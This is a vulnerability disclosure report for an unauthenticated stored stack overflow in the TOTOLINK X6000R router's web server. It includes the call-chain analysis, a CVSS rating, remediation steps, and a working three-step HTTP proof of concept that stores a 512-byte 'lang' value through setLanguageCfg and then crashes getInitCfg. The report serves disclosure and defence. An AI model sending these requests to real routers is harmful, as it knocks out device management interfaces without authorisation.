# Report 04 — Unauthenticated Stack Buffer Overflow in getInitCfg via Stored Language Setting (X6000R)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | X6000R |
| Firmware | V9.4.0cu.1360_B20241207 |
| SHA-256 | `32f11a6f07b1d8e8598ae1a028d9dca58096a7d3b8e0677f5285db3672e051b6` |
| Binary | `/usr/sbin/shttpd` (endpoint `POST /cgi-bin/cstecgi.cgi`) |
| Function | `setLanguageCfg` (callback `0x00411f5c`) → `getInitCfg` (callback `0x0040c784`) |
| CWE | CWE-121 / CWE-306 |
| Auth required | No |
| CVSS 3.1 | 5.3 — AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L (MEDIUM) |
| Firmware download | https://www.totolink.net/ (X6000R download page) |

## Summary

Both `setLanguageCfg` and `getInitCfg` are reachable without authentication. `setLanguageCfg` stores the request field `lang` into `system.main.lang_type` with no length limit. `getInitCfg` later reads that value with `Uci_Get_Str` into a **32-byte** stack slot without a size argument; the underlying `sprintf` copies the whole stored value. A 512-byte `lang` therefore causes a persistent stack overflow that crashes every subsequent `getInitCfg` request (the page-initialisation request of the web UI).

## Root Cause

### Vulnerability — unbounded stored value read into a fixed stack slot

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setLanguageCfg","lang":"<512 bytes>","langAutoFlag":"0"}   (no auth)
  -> record 0x004487d8, auth flag = 0 -> callback 0x00411f5c
  -> Uci_Set_Str("main.lang_type", lang)  (0x00411ff8)  -- no length check, committed

POST /cgi-bin/cstecgi.cgi  {"topicurl":"getInitCfg"}   (no auth)
  -> record 0x004483c8, auth flag = 0 -> callback 0x0040c784 (frame 0x220)
  -> Uci_Get_Str("main.lang_type", sp+0x78)   (0x0040c95c)  -- 32 bytes available
     -> cs_uci_get_option -> sprintf(dst, ...)  (libcscommon.so 0x12014, no size)
  -> stack overwritten past the canary at sp+0x218 -> crash
```

## PoC

### Environment

- Vendor `/usr/sbin/shttpd` (AArch64) executed under QEMU user-mode/PRoot in rootless user, network and PID namespaces.
- Requests are real HTTP requests to the emulated web server, sent **without any cookie, token or prior login**.
- Loopback / synthetic LAN addresses only; no physical router or external network was contacted. Synthetic data only.

### Step 1 — Control

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"getInitCfg"}
```

On a clean configuration: HTTP 200.

### Step 2 — Store an oversized language value

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"setLanguageCfg","lang":"AAAA...(512 x A)","langAutoFlag":"0"}
```

All 512 bytes are persisted as `option lang_type` in `/etc/config/system`.

### Step 3 — Trigger

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"getInitCfg"}
```

The connection closes without a response; QEMU reports `SIGSEGV` in the web server request path. A subsequent `{"topicurl":"getLoginCfg"}` request still returns HTTP 200.

### Oracle scripts

| File | Purpose |
|---|---|
| `runs/lang_config_stack_probe_1.py`, `runs/run_lang_config_stack_probe_1.sh` | Store the oversized `lang` value |
| `runs/lang_config_reader_probe_1.py`, `runs/run_lang_config_reader_probe_1.sh` | Trigger `getInitCfg` and run the control |

## Impact

- Unauthenticated, persistent stack corruption: once the value is stored, every `getInitCfg` request crashes, breaking the web interface's initialisation until the setting is repaired.

**Preconditions:** network access to the web management interface; no credentials.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode / PRoot, isolated namespaces (exact vendor web server) |
| Reproduction level | HTTP requests to the vendor web server (end-to-end within the emulator) |
| Authentication used | None (no cookie / token) |
| Network isolation | Loopback-only / private namespace |
| Controls | Clean-state `getInitCfg` returns 200; `getLoginCfg` keeps working after the crash |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `runs/lang_config_stack_probe_1.py`, `runs/lang_config_reader_probe_1.py` |

## Limitations

- The copy starts above the function's saved return address and crosses the stack canary, so control-flow hijacking was not demonstrated; the impact is a per-request crash, not a full service outage.
- Boot-time behaviour with the poisoned setting and behaviour on a physical device were not verified.

## Remediation

1. Require authentication for `setLanguageCfg`.
2. Validate `lang` against the list of supported language codes.
3. Pass the destination size to `Uci_Get_Str` and use `snprintf`.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
